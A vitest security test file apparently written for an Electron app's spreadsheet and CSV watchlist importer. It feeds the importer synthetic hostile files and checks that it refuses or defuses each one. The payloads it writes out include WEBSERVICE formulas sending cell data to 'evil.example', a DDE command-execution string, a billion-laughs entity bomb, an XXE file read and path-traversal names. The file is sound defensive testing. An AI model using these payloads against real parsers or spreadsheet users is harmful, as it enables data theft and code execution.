/**
 * M5 Tester B — hostile spreadsheets for the watchlist import: formula cells, XML entity tricks, a
 * huge shared string, CSV with NUL / BOM / non-UTF-8 bytes / enormous cells, 60k+ rows, control and
 * bidi characters in names, and where the parsing runs. Everything is synthetic.
 */
import { mkdirSync, readFileSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import JSZip from 'jszip';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { initCore, type Core } from '../../../src/main/db/bootstrap';
import { createIpcRouter, type IpcHandlers, type IpcSenderEvent } from '../../../src/main/ipc/router';
import { createDiscoveryRepos, createWatchlistRepos } from '../../../src/main/repos';
import { safeCellText } from '../../../src/main/tracker/sanitize';
import { registerWatchlistHandlers } from '../../../src/main/watchlist/handlers';
import { createWatchlistImporter } from '../../../src/main/watchlist/import';
import { createWatchlistService } from '../../../src/main/watchlist/service';
import { company } from '../../../src/main/db/schema';
import { ImportPickResultSchema, type ImportPreview } from '../../../src/shared/contracts';
import { fakeKeyWrapper, MIGRATIONS_FOLDER, tempDir } from '../../helpers/security-core';
import { expectWithinBudget } from '../../helpers/perf';
import { HEADER, inProcessHost, row, workbook } from '../../unit/m5-1/helpers';

let tmp: { dir: string; cleanup(): void };
let core: Core;
let handlers: IpcHandlers;
let picked: string | null;
const logged: unknown[] = [];
const log = {
  info: (...a: unknown[]) => logged.push(a),
  warn: (...a: unknown[]) => logged.push(a),
  error: (...a: unknown[]) => logged.push(a),
  debug: (...a: unknown[]) => logged.push(a),
  child: () => log,
};
const SECRET_DIR = 'Private Folder testerB';

beforeEach(async () => {
  logged.length = 0;
  tmp = tempDir('rozgar-m5-tb-imp-');
  core = await initCore({ userData: join(tmp.dir, 'userData'), keyWrapper: fakeKeyWrapper(), migrationsFolder: MIGRATIONS_FOLDER, version: '0.0.0-test' });
  const repos = createDiscoveryRepos(core.db.orm);
  const watch = createWatchlistRepos(core.db.orm);
  const importer = createWatchlistImporter({ orm: core.db.orm, companies: repos.companies, imports: watch.imports, excelHost: inProcessHost(), log: log as never });
  handlers = {};
  registerWatchlistHandlers(handlers, {
    importer,
    service: createWatchlistService({ orm: core.db.orm, companies: repos.companies, repos: watch }),
    pickFile: () => Promise.resolve(picked),
    log: log as never,
  });
});
afterEach(() => {
  core.close();
  tmp.cleanup();
});

const dispatch = (channel: string, input?: unknown) =>
  createIpcRouter({ handlers, isTrustedSender: () => true, onInternalError: () => undefined }).dispatch(channel, { sender: null } as unknown as IpcSenderEvent, input);

async function pick(name: string, data: Uint8Array | string) {
  mkdirSync(join(tmp.dir, SECRET_DIR), { recursive: true });
  const path = join(tmp.dir, SECRET_DIR, name);
  writeFileSync(path, data);
  picked = path;
  const r = await dispatch('watchlist.importPick');
  expect(JSON.stringify(r)).not.toContain(SECRET_DIR);
  return r;
}
const preview = (r: Awaited<ReturnType<typeof dispatch>>) => ImportPickResultSchema.parse(r.ok ? r.data : null) as ImportPreview;
const names = () => core.db.orm.select({ name: company.name }).from(company).all().map((r) => r.name);

async function commitAll(p: ImportPreview) {
  return dispatch('watchlist.importCommit', { token: p.token, includeRowIds: p.reviewRows.map((r) => r.rowId), includeOff: true });
}

/** Rewrites one part of an ExcelJS-made workbook. */
async function patchXlsx(data: Buffer, part: string, edit: (xml: string) => string): Promise<Buffer> {
  const zip = await JSZip.loadAsync(data);
  const xml = await zip.file(part)!.async('string');
  zip.file(part, edit(xml));
  return Buffer.from(await zip.generateAsync({ type: 'nodebuffer', compression: 'DEFLATE' }));
}

describe('formula cells are never evaluated', () => {
  it('xlsx formula cells give only their cached value (or nothing); the formula text never shows up', async () => {
    const data = await workbook({
      All: [
        HEADER,
        row('Cached Co', 'ON', { formula: 'WEBSERVICE("https://evil.example/?"&A1)', result: 'https://cached.example/careers' }),
        row('No Cache Co', 'ON', { formula: 'HYPERLINK("https://evil.example/","Careers")' }),
        [{ formula: 'CONCAT("Formula"," Name Co")', result: 'Formula Name Co' }, 'ON', 'X', 'R', '1', null, 'https://named.example/careers', 'careers_page'],
      ],
    });
    const r = await pick('formulas.xlsx', data);
    const p = preview(r);
    expect(JSON.stringify(p)).not.toMatch(/WEBSERVICE|HYPERLINK|evil\.example|CONCAT/);
    await commitAll(p);
    const rows = core.db.orm.select({ name: company.name, url: company.careersUrl }).from(company).all();
    expect(rows).toEqual(expect.arrayContaining([{ name: 'Cached Co', url: 'https://cached.example/careers' }, { name: 'Formula Name Co', url: 'https://named.example/careers' }]));
    expect(JSON.stringify(rows)).not.toMatch(/evil\.example/);
  });

  it('a formula-looking company name is stored as text, and the tracker defuses it if it is ever written there', async () => {
    const dde = `=cmd|' /C calc'!A0`;
    const r = await pick('dde.csv', `Company Name,Careers / Job Board Link\n"${dde}",https://dde.example/careers\n"=WEBSERVICE(""https://evil.example"")",https://ws.example/careers\n@SUM(1),https://at.example/careers\n`);
    await commitAll(preview(r));
    expect(names().sort()).toEqual(['=WEBSERVICE("https://evil.example")', dde, '@SUM(1)'].sort());
    for (const n of names()) expect(safeCellText(n).text.startsWith("'")).toBe(true);
  });
});

describe('XML tricks and oversized parts', () => {
  it('a billion-laughs DOCTYPE in sharedStrings.xml is refused quickly, nothing is imported', async () => {
    const base = await workbook({ All: [HEADER, row('Laughs Co', 'ON', 'https://laughs.example/careers')] });
    const bomb = await patchXlsx(base, 'xl/sharedStrings.xml', (xml) => {
      const ents = ['<!ENTITY a0 "lol">', ...Array.from({ length: 9 }, (_, i) => `<!ENTITY a${i + 1} "${`&a${i};`.repeat(10)}">`)].join('');
      return xml.replace('<sst', `<!DOCTYPE sst [${ents}]><sst`).replace('Laughs Co', '&a9;');
    });
    const ms = Date.now();
    const r = await pick('laughs.xlsx', bomb);
    expect(Date.now() - ms).toBeLessThan(10_000);
    expect(r).toMatchObject({ ok: false, error: { code: 'FAILED' } });
    expect(names()).toEqual([]);
  });

  it('an external-entity (XXE) reference never reads a local file', async () => {
    const secretFile = join(tmp.dir, 'xxe-secret.txt');
    writeFileSync(secretFile, 'XXE-CANARY-7731');
    const base = await workbook({ All: [HEADER, row('Xxe Co', 'ON', 'https://xxe.example/careers')] });
    const xxe = await patchXlsx(base, 'xl/sharedStrings.xml', (xml) =>
      xml.replace('<sst', `<!DOCTYPE sst [<!ENTITY x SYSTEM "file://${secretFile}">]><sst`).replace('Xxe Co', '&x;'),
    );
    const r = await pick('xxe.xlsx', xxe);
    expect(JSON.stringify(r)).not.toContain('XXE-CANARY');
    if (r.ok) await commitAll(preview(r));
    expect(JSON.stringify(names())).not.toContain('XXE-CANARY');
  });

  it('a 10 MB shared string (compresses to a few KB) is refused or cut to 2,000 chars', async () => {
    const base = await workbook({ All: [HEADER, row('PLACEHOLDER', 'ON', 'https://huge.example/careers')] });
    const huge = await patchXlsx(base, 'xl/sharedStrings.xml', (xml) => xml.replace('PLACEHOLDER', 'H'.repeat(10_000_000)));
    expect(huge.byteLength).toBeLessThan(1_000_000);
    const r = await pick('huge.xlsx', huge);
    if (r.ok) {
      await commitAll(preview(r));
      expect(names().every((n) => n.length <= 300)).toBe(true);
    } else {
      expect(r).toMatchObject({ error: { code: 'FAILED' } });
    }
  });
});

describe('hostile CSV', () => {
  it('a BOM is not part of the first header', async () => {
    const r = await pick('bom.csv', '\ufeffCompany Name,Careers / Job Board Link\nBom Co,https://bom.example/careers\n');
    await commitAll(preview(r));
    expect(names()).toEqual(['Bom Co']);
  });

  // B5-B06 (also): the NUL-byte "binary file" check only looks at the first 64 KB, and nothing strips
  // NUL later, so a NUL byte after that point ends up inside a stored company name.
  it('B5-B06: a NUL byte after the first 64 KB never reaches a stored company name', async () => {
    const pad = 'Filler Co,https://filler.example/careers\n'.repeat(2000);
    const r = await pick('nul.csv', `Company Name,Careers / Job Board Link\n${pad}Nul\u0000Co,https://nul.example/careers\n`);
    if (r.ok) await commitAll(preview(r));
    expect(names().some((n) => n.includes('\u0000'))).toBe(false);
  });

  it('non-UTF-8 bytes are refused with a message (no mojibake rows)', async () => {
    const latin1 = Buffer.concat([Buffer.from('Company Name,Careers / Job Board Link\nCaf'), Buffer.from([0xe9]), Buffer.from(' Co,https://cafe.example/careers\n')]);
    expect(await pick('latin1.csv', latin1)).toMatchObject({ ok: false, error: { code: 'FAILED' } });
  });

  it('an enormous cell and an enormous line are cut, in linear time', async () => {
    const r = await pick('wide.csv', `Company Name,Careers / Job Board Link,Note\nWide Co,https://wide.example/careers,"${'n'.repeat(20_000_000)}"\n${'Big Co'.repeat(100_000)},https://big.example/careers\n`);
    const p = preview(r);
    await commitAll(p);
    expect(names().every((n) => n.length <= 300)).toBe(true);
  });

  it('60,001 data rows are refused', async () => {
    const lines = Array.from({ length: 60_001 }, (_, i) => `Co ${i},https://c${i}.example/careers`);
    expect(await pick('rows.csv', `Company Name,Careers / Job Board Link\n${lines.join('\n')}\n`)).toMatchObject({ ok: false, error: { code: 'FAILED', message: expect.stringMatching(/too big/) as unknown } });
  });

  it('a csv renamed to .tsv and a zip renamed to .csv are handled by content, not by name', async () => {
    const zip = await workbook({ All: [HEADER] });
    expect(await pick('zip.csv', zip)).toMatchObject({ ok: false, error: { code: 'FAILED' } });
    expect(await pick('pdf.csv', '%PDF-1.7\nCompany Name,Careers\n')).toMatchObject({ ok: false, error: { code: 'FAILED' } });
  });
});

describe('names with control, bidi and path characters', () => {
  it('path-like names and sheet names are data only (no file is created, nothing escapes)', async () => {
    const data = await workbook({ 'All': [HEADER, row('../../../../etc/passwd', 'ON', 'https://path.example/careers'), row('C:\\Windows\\System32', 'ON', 'https://win.example/careers')] });
    const r = await pick('../../evil name.xlsx', data);
    const p = preview(r);
    expect(p.fileName).not.toMatch(/[/\\]/);
    await commitAll(p);
    expect(names().sort()).toEqual(['../../../../etc/passwd', 'C:\\Windows\\System32']);
  });

  // B5-B06: `cleanCompanyName` only collapses whitespace, so C0 control characters (BEL, ESC, NUL), bidi
  // overrides and zero-width characters from a spreadsheet are stored in company names and shown in
  // the Watchlist, alerts, notices and every later job of that board (name spoofing).
  it('B5-B06: control, bidi and zero-width characters are stripped from imported company names', async () => {
    const r = await pick('ctl.csv', 'Company Name,Careers / Job Board Link\n"Acme\u0007\u001b[31m Corp",https://ctl.example/careers\n"Good\u202eliveE\u202c Co",https://bidi.example/careers\n"Zero\u200bWidth",https://zw.example/careers\n');
    await commitAll(preview(r));
    expect(names().length).toBe(3);
    // eslint-disable-next-line no-control-regex
    for (const n of names()) expect(n).not.toMatch(/[\u0000-\u001f\u007f\u202a-\u202e\u2066-\u2069\u200b-\u200f\u061c]/);
  });
});

describe('where parsing runs, and what leaks', () => {
  it('main never imports ExcelJS for the import: extraction lives only in the worker module', () => {
    const root = process.cwd();
    const idx = readFileSync(join(root, 'src/main/watchlist/import/index.ts'), 'utf8');
    expect(idx).not.toMatch(/from ['"]exceljs['"]/);
    expect(idx).not.toMatch(/from ['"]\.\/extract['"]/);
    for (const f of ['parse.ts', 'plan.ts']) expect(readFileSync(join(root, 'src/main/watchlist/import', f), 'utf8')).not.toMatch(/exceljs/);
    // Production wiring passes the Electron utility-process forker (B2-02) to the importer.
    const main = readFileSync(join(root, 'src/main/index.ts'), 'utf8');
    const block = main.slice(main.indexOf('createWatchlistImporter({'), main.indexOf('createWatchlistImporter({') + 600);
    expect(block).toMatch(/excelWorker:\s*\{\s*fork:\s*electronUtilityForker/);
    expect(block).not.toMatch(/excelHost|inProcess|runExcelRequest/);
  });

  it('every failure message and log line carries no path and no cell content', async () => {
    await pick('corrupt.xlsx', Buffer.from([0x50, 0x4b, 0x03, 0x04, 1, 2, 3]));
    await pick('noheader.csv', 'foo,bar\nSecretCellValue,https://secretcell.example/\n');
    await pick('wrong.txt', 'x');
    const text = JSON.stringify(logged);
    expect(text).not.toContain(SECRET_DIR);
    expect(text).not.toContain(tmp.dir);
    expect(text).not.toMatch(/SecretCellValue|secretcell/);
  });

  it('parsing 60,000 rows stays fast enough for main-thread planning', () => {
    const lines = Array.from({ length: 60_000 }, (_, i) => `Co ${i},https://c${i % 3000}.example/careers/${i}`);
    const csv = `Company Name,Careers / Job Board Link\n${lines.join('\n')}\n`;
    const importer = createWatchlistImporter({ orm: core.db.orm, companies: createDiscoveryRepos(core.db.orm).companies, imports: createWatchlistRepos(core.db.orm).imports });
    const sheets = [{ name: 'CSV', rows: csv.trim().split('\n').map((l) => l.split(',')) }];
    expectWithinBudget(() => importer.previewSheets('rows.csv', sheets), 5000, '60k-row plan');
  });
});
